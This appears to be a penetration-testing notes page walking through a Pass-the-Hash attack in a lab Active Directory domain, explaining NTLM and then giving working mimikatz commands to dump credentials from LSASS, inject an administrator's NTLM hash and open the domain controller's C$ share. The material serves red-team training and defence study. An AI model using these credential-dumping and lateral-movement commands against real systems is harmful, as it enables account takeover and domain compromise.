---
description: >-
  Active Directory security notes for Pass-the-Hash on Windows, covering
  enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation
  workflow, and validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Pass-the-Hash on Windows

If a machine connects to an SMB share with an IP instead of the hostname, authentication often goes through NTLM.

Example:

```powershell
dir //172.16.0.10/c$
```

<figure><img src="../../.gitbook/assets/image (3309).png" alt="" width="563"><figcaption></figcaption></figure>

{% hint style="info" %}
NTLM (NT LAN Manager) is a suite of security protocols developed by Microsoft. It mainly allows users to be authenticated on a computer network, that is to say, to verify their identity when they try to access a computer, a server or a shared folder. NTLM works by exchanging encrypted information between the user and the server to avoid sending the password directly over the network. Although it has long been used in Windows environments, this protocol is now gradually being replaced by Kerberos, considered more secure and more efficient.
{% endhint %}

From `WS01`, we see that access depends on the context already loaded in memory.

Here, no new authentication is requested, because the process reuses the secrets already present in `LSASS`.

```bash
 dir //172.16.0.10/c$
```

<figure><img src="../../.gitbook/assets/image (27) (1).png" alt=""><figcaption></figcaption></figure>

We can then inject the NTLM hash of another account, for example `administrador`.

```bash
./mimikatz.exe

sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (28) (1).png" alt=""><figcaption></figcaption></figure>

With `mimikatz`, we are launching a Pass-the-Hash.

```bash
sekurlsa::pth /user:administrador /domain:whoami.local /ntlm:a87f3a337d73085c45f9416be5787d86
```

A new console opens in the context of this account.

We can then access the domain controller's resources with this identity.

```powershell
dir //172.16.0.100/c$
```

<figure><img src="../../.gitbook/assets/image (30) (1).png" alt=""><figcaption></figcaption></figure>
